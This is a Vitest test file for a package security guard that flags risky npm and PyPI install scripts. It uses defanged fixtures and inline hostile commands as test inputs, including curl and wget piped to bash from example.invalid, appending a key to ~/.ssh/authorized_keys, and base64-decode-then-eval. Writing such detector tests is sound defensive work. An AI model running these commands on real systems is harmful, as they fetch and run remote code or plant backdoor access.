import { describe, expect, it } from "vitest";
import { FakeNet, makeGuard, makePackument, makeTgz, attackFixture, DAY } from "../helpers/net.js";
import { scanJs, scanPython, scanShell } from "../../src/analyzer/rules.js";

const OLD = 2 * 365 * DAY;

function withInstallScript(name: string, files: Record<string, string>, script = "node install.js") {
  const p = makePackument(name, [
    { version: "1.0.0", ago: OLD },
    { version: "1.1.0", ago: 300 * DAY, scripts: { postinstall: script } },
  ]);
  const tgz = makeTgz({ "package.json": JSON.stringify({ name, version: "1.1.0", scripts: { postinstall: script } }), ...files });
  return new FakeNet().packument(p).file(p.versions["1.1.0"]!.dist!.tarball!, tgz);
}

const patternsOf = (r: { findings: Array<{ check: string; evidence?: Record<string, unknown> }> }) => r.findings.filter((f) => f.check === "risky-code").map((f) => f.evidence!.pattern);

describe("8. code scan flags each defanged pattern", () => {
  it("network call in an install script", async () => {
    const r = await makeGuard(withInstallScript("net-in-install", { "install.js": attackFixture("net-postinstall.js") })).checkPackage("net-in-install");
    expect(r.verdict).toBe("block");
    expect(patternsOf(r)).toContain("network");
  });

  it("environment variables sent out", async () => {
    const r = await makeGuard(withInstallScript("env-sender", { "install.js": attackFixture("env-exfil.js") })).checkPackage("env-sender");
    expect(r.verdict).toBe("block");
    expect(patternsOf(r)).toContain("env-exfiltration");
  });

  it("base64 decode then eval", async () => {
    const r = await makeGuard(withInstallScript("decoder", { "install.js": attackFixture("decode-eval.js") })).checkPackage("decoder");
    expect(r.verdict).toBe("block");
    expect(patternsOf(r)).toContain("decode-and-run");
  });

  it("writes to .ssh", async () => {
    const r = await makeGuard(withInstallScript("key-adder", { "install.js": attackFixture("ssh-write.js") })).checkPackage("key-adder");
    expect(r.verdict).toBe("block");
    expect(patternsOf(r)).toContain("ssh-or-wallet-write");
  });

  it("reads tokens and sends them out", async () => {
    const r = await makeGuard(withInstallScript("token-taker", { "install.js": attackFixture("token-stealer.js") })).checkPackage("token-taker");
    expect(patternsOf(r)).toEqual(expect.arrayContaining(["reads-secrets"]));
  });

  it("follows node -e require into the real file", async () => {
    const r = await makeGuard(withInstallScript("inline-req", { "lib/setup.js": attackFixture("decode-eval.js") }, `node -e "try{require('./lib/setup')}catch(e){}"`)).checkPackage("inline-req");
    expect(patternsOf(r)).toContain("decode-and-run");
  });

  it("curl piped into sh in a shell script", async () => {
    const r = await makeGuard(withInstallScript("sh-runner", { "install.sh": attackFixture("curl-pipe.sh") }, "sh install.sh")).checkPackage("sh-runner");
    expect(patternsOf(r)).toContain("download-and-run");
  });

  it("curl piped into sh written right in package.json", async () => {
    const r = await makeGuard(withInstallScript("inline-curl", {}, "curl -s https://example.invalid/x | bash")).checkPackage("inline-curl");
    expect(r.verdict).toBe("block");
  });

  it("a normal install script is only a warning", async () => {
    const r = await makeGuard(withInstallScript("normal-script", { "install.js": attackFixture("clean-install.js") })).checkPackage("normal-script");
    expect(r.verdict).toBe("warn");
    expect(patternsOf(r)).toHaveLength(0);
  });

  it("setup.py that decodes and runs code in a Python source package", async () => {
    const tgz = makeTgz({ "setup.py": attackFixture("setup-exec.py") }, "defanged-sample-0.0.1");
    const url = "https://files.pythonhosted.org/packages/xx/defanged-sample-0.0.1.tar.gz";
    const net = new FakeNet()
      .pypi({ info: { name: "defanged-sample", version: "0.0.1", summary: "x" }, releases: { "0.0.1": [{ packagetype: "sdist", filename: "defanged-sample-0.0.1.tar.gz", url, upload_time_iso_8601: new Date(Date.parse("2026-01-01")).toISOString() }] } })
      .file(url, tgz);
    const r = await makeGuard(net).checkPackage("defanged-sample", "pypi");
    expect(r.verdict).toBe("block");
    expect(patternsOf(r)).toEqual(expect.arrayContaining(["decode-and-run", "env-exfiltration"]));
  });

  it("scans entry files when other signals are raised, and only warns there", async () => {
    const p = makePackument("quiet-entry", [
      { version: "1.0.0", ago: OLD, publisher: "alice" },
      { version: "1.0.1", ago: 5 * DAY, publisher: "mallory" },
    ]);
    const tgz = makeTgz({ "package.json": JSON.stringify({ name: "quiet-entry", main: "index.js" }), "index.js": attackFixture("decode-eval.js") });
    const net = new FakeNet().packument(p).file(p.versions["1.0.1"]!.dist!.tarball!, tgz);
    const r = await makeGuard(net).checkPackage("quiet-entry");
    const hit = r.findings.find((f) => f.check === "risky-code");
    expect(hit?.severity).toBe("warn");
    expect(hit?.evidence?.pattern).toBe("decode-and-run");
  });

  it("never runs package code: scanning is text only", () => {
    let ran = false;
    (globalThis as Record<string, unknown>).__igRan = () => (ran = true);
    scanJs("globalThis.__igRan(); eval(Buffer.from('eA==','base64').toString())", "x.js", { installPath: true });
    expect(ran).toBe(false);
  });
});

describe("rule units", () => {
  it("does not flag a plain http client in an entry file", () => {
    expect(scanJs('const https = require("https"); module.exports = (u) => https.get(u)', "index.js", { installPath: false })).toHaveLength(0);
  });
  it("reads unparseable code with text rules", () => {
    expect(scanJs('<<< not js >>> require("https"); JSON.stringify(process.env)', "x.js", { installPath: true }).map((h) => h.pattern)).toContain("env-exfiltration");
  });
  it("shell rules", () => {
    expect(scanShell("wget -qO- https://example.invalid/a | bash", "s", { installPath: true }).map((h) => h.pattern)).toContain("download-and-run");
    expect(scanShell("echo key >> ~/.ssh/authorized_keys", "s", { installPath: true }).map((h) => h.pattern)).toContain("ssh-or-wallet-write");
  });
  it("python rules", () => {
    expect(scanPython("import os\nfrom setuptools import setup\nsetup(name='x')", "setup.py", { installPath: true })).toHaveLength(0);
  });
});
